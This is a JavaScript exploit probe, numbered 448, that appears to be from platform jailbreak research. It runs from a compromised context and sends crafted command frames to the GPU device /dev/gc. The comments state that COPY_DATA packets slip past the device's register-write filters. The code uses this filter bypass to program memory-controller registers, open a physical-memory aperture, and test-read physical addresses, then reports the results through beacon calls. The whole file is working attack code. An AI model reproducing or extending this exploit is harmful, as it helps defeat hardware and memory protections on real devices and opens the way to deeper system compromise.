// probe448 — open the GMC system aperture via COPY_DATA reg->reg.
// probe447: COPY_DATA wrote 0x2985=0x1C00 (the WRITE_DATA/SET_CONFIG filters did
// not cover COPY_DATA). Now program the full narrow window:
//   0x2985 = 0x1C00  (LOW  = 0x70000000 >> 18)
//   0x2986 = 0x1C01  (HIGH = 0x70040000 >> 18)
//   0x2841 = 3       (invalidate L1/L2)
// 0x2987 already has SYSTEM_ACCESS_MODE=3, so vmid0 inside the window is
// physical=logical. Then a TC/L2 read of 0x70000000 vs 0x6ff00000 (outside)
// decides whether the aperture is real.
//
// Rounds: 0 open | 1..6 program regs | 7,8 read 0x2986 | 9,10 tc in |
//         11,12 tc out | 13 summary
const READ = 0x40108129, FRAME = 0xc0488131, CLOSE = 0xc0088133;
let P = 0, F = 0, C = 0, ro = 0, fd = -1;
let vals = {}, tcIn = 0, tcOut = 0, high = 0;
function zero(F) { for (let i = 0; i < 72; i++) write8(F + i, 0); }
function regwriteframe(reg, value) {
  zero(F);
  write32(F + 0x30, 0xc0021000);
  write32(F + 0x34, 0x80000000);
  write32(F + 0x38, 0x80000000);
  write32(F + 0x3c, 0x00000000);
  write32(F + 0x04, 0xc0033700);
  write32(F + 0x08, 0x00100000);
  write32(F + 0x0c, reg);
  write32(F + 0x10, 0x00000000);
  write32(F + 0x14, value);
  write32(F + 0x18, 0x00000000);
  write32(F + 0x1c, 0x00000000);
}
function copyframe(ctrl, src, dst) {
  zero(F);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000);
  write32(F + 0x0c, ctrl);
  write32(F + 0x10, src);
  write32(F + 0x14, 0x00000000);
  write32(F + 0x18, dst);
  write32(F + 0x1c, 0x00000000);
}
function copytc(lo, hi) {
  zero(F);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000);
  write32(F + 0x0c, 0x00100002);
  write32(F + 0x10, lo);
  write32(F + 0x14, hi);
  write32(F + 0x18, 0x0000226e);
  write32(F + 0x1c, 0x00000000);
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  F = malloc(72); C = malloc(8); ro = malloc(16);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  globalThis.POC_ROUNDS = 14;
  globalThis.PROBE_OUTPUTS = [{ tag: 'r', addr: ro, length: 16 }];
}
function u64(a) { const b = native_context.stage.backing; return BigInt(stage_view.getUint32(a - b, true)) | (BigInt(stage_view.getUint32(a - b + 4, true)) << 32n); }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  const FR = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: tag });
  const RD = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: tag });
  const CL = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: tag });
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) { regwriteframe(0x226e, 0x1C00); return [FR('w1'), RD('f1'), CL('c1'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 2) { copyframe(0x00100000, 0x226e, 0x2985); return [FR('cp5'), RD('f2'), CL('c2'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 3) { regwriteframe(0x226e, 0x1C01); return [FR('w3'), RD('f3'), CL('c3'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 4) { copyframe(0x00100000, 0x226e, 0x2986); return [FR('cp6'), RD('f4'), CL('c4'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 5) { regwriteframe(0x226e, 0x00000003); return [FR('w5'), RD('f5'), CL('c5'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 6) { copyframe(0x00100000, 0x226e, 0x2841); return [FR('cpInv'), RD('f6'), CL('c6'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 7) { copyframe(0x00000000, 0x2986, 0x226e); return [FR('cpR'), RD('f7'), CL('c7'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 8) return [RD('r8'), { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 9) { copytc(0x70000000, 0); return [FR('tcIn'), RD('f9'), CL('c9'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 10) return [RD('r10'), { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 11) { copytc(0x6ff00000, 0); return [FR('tcOut'), RD('f11'), CL('c11'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 12) return [RD('r12'), { address: t.errno_fn, args: [], tag: 'errno' }];
  return [{ address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const n = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  const val = () => Number((u64(ro) >> 8n) & 0xffffffffn);
  if (R === 0) { fd = n(v[1]); return false; }
  if (R >= 1 && R <= 7) { vals[R] = n(v[1]); return false; }
  if (R === 8) { high = val(); beacon('P448H', `0x2986=0x${high.toString(16)}|w=${vals[1]},${vals[2]},${vals[3]},${vals[4]},${vals[5]},${vals[6]},${vals[7]}`); return false; }
  if (R === 10) { tcIn = val(); beacon('P448I', `in=0x${tcIn.toString(16)}`); return false; }
  if (R === 12) { tcOut = val(); beacon('P448O', `out=0x${tcOut.toString(16)}|same=${tcIn === tcOut ? 1 : 0}`); return false; }
  beacon('P448', `fd=${fd}|high=0x${high.toString(16)}|in=0x${tcIn.toString(16)}|out=0x${tcOut.toString(16)}|faultIn=${tcIn === 0x0ff00000 ? 1 : 0}`);
  return false;
}
function poc_finish() {}
